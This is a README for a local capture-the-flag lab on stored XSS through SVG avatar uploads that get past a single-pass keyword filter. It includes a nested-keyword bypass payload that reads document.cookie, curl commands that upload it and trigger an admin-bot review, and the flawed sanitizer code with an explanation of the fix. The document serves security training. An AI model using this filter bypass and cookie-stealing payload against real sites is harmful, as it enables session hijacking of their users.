# SVG Upload Stored XSS — Hard

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Hard — comprehensive keyword stripping, single pass (not recursive)

## Real-World Context

The same bug class as Lab 2 (Stored XSS) Hard, in a new setting: file
upload content scanners ("clean this file of dangerous patterns"
rather than reject it outright) are just as prone to single-pass
removal bugs as a comment filter is. If you've solved Lab 2 Hard, the
technique here is identical — a useful reminder that this exact bug
class shows up anywhere text gets "cleaned" via simple substring
removal, not just in one specific feature.

## Objective

AvatarHub now strips `script`, `onload`, `onerror`, `onclick`, and
`ontoggle` from uploads — comprehensively, this time. Get an event
handler to survive anyway.

Flag: `FLAG{svg_upload_stored_xss_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11403
```

Visit: `http://localhost:11403`

## Tools to Use

- **Burp Suite** (Repeater) — upload candidates, check the stored
  content on `/profile`
- **curl** — upload the payload and trigger/poll the review

## Hints

1. Confirm `ontoggle` is genuinely stripped now, not just rejected.
2. The filter removes each keyword in one pass — it doesn't re-check
   its own output.
3. What if the keyword appears *inside a longer version of itself* —
   with extra copies of its own letters stuffed in the middle?

## Curl Hints

```bash
PAYLOAD='<svg onlonloadoad=fetch("/exfil?stolen="+document.cookie)>'

curl -s -X POST http://localhost:11403/upload-avatar \
  -H "Content-Type: image/svg+xml" \
  --data-binary "$PAYLOAD"

curl -s http://localhost:11403/flag-for-review
sleep 2
curl -s http://localhost:11403/check-solve
```

## What's Actually Happening (read after solving)

```js
function cleanUpload(input) {
  let out = input;
  for (const word of ['script', 'onload', 'onerror', 'onclick', 'ontoggle']) {
    out = out.replace(new RegExp(word, 'gi'), '');   // 🚨 single pass, not recursive
  }
  return out;
}
```

`"onlonloadoad"` contains `"onload"` starting at index 3. Removing it
leaves `"onl"` (indices 0–2) joined to `"oad"` (indices 9–11) — which
spells `"onload"` all over again, and the `.replace()` call has already
moved on to the next keyword in the list by the time that happens. See
Lab 2 Hard's notes for the full explanation and the real fix (parse
properly, or use an actively maintained sanitizer/scanner library —
never hand-rolled single-pass substring removal).
